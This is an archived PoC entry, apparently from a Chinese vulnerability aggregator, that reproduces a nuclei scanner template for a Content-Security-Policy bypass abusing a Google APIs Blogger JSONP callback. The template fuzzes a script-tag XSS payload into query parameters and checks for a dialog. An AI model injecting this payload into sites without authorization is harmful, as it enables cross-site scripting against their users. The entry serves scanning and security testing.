---
title: 'googleapis-blogger-csp-bypass: Content-Security-Policy Bypass - Google APIs Blogger'
cve: ''
severity: 中危
type: ''
vendor: ''
product: googleapis-blogger
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/googleapis-blogger-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/ASdYKj6Qdwa6rmSBit4aBqZr-zhsE7nndA_MwyAIQmG8kokUbcEzorw6mpylYy0xM008uHKlLtXnX-NQE9-SG4HqQECxBTg4-0GEhMMZ1msDxvxvivWHehaVxkx-QYKDXQ
references:
- https://s4e.io/tools/google-apis-blogger-content-security-policy-bypass-scanner
- https://blog.deepsec.net/bypassing-csp-via-ajax-googleapis-com-dawid-czagan/
- https://www.youtube.com/watch?v=tTK4SZXB734
- https://ccsecuritytraining.com/bypassing-csp-via-ajax-googleapis-com/
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-google-storage_28238
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://blog.deteact.com/csp-bypass/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://github.com/qazbnm456/awesome-security-trivia/blob/master/Ways-to-bypass-CSP.md
- https://www.cobalt.io/blog/csp-and-bypasses
- https://hackerone.com/reports/199779
---

# googleapis-blogger-csp-bypass: Content-Security-Policy Bypass - Google APIs Blogger

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ASdYKj6Qdwa6rmSBit4aBqZr-zhsE7nndA_MwyAIQmG8kokUbcEzorw6mpylYy0xM008uHKlLtXnX-NQE9-SG4HqQECxBTg4-0GEhMMZ1msDxvxvivWHehaVxkx-QYKDXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：googleapis-blogger
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: googleapis-blogger-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google APIs Blogger
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,googleapis-blogger,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "googleapis.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: googleapis_blogger_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://www.googleapis.com/blogger/v3/blogs/1/posts/1?callback=alert()"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "googleapis_blogger_csp_xss == true"
# digest: 490a0046304402200d22582e4efbeb7027a57d71d752767fd700bfad21cb92b4b553ddb37045ad1b0220415a91a62084e0192d76167483375349dff6db21b65f6418563a2ffed12ffac6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_googleapis-blogger-csp-bypass-content-security-policy-bypass-google-apis-blogger.yaml`](../../pocs/2025/2025_googleapis-blogger-csp-bypass-content-security-policy-bypass-google-apis-blogger.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/googleapis-blogger-csp-bypass.yaml
- https://s4e.io/tools/google-apis-blogger-content-security-policy-bypass-scanner
- https://blog.deepsec.net/bypassing-csp-via-ajax-googleapis-com-dawid-czagan/
- https://www.youtube.com/watch?v=tTK4SZXB734
- https://ccsecuritytraining.com/bypassing-csp-via-ajax-googleapis-com/
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-google-storage_28238
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://blog.deteact.com/csp-bypass/
- https://www.blackhillsinfosec.com/jsonpeek-and-csp-b-gone/
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://github.com/qazbnm456/awesome-security-trivia/blob/master/Ways-to-bypass-CSP.md
- https://www.cobalt.io/blog/csp-and-bypasses
- https://hackerone.com/reports/199779
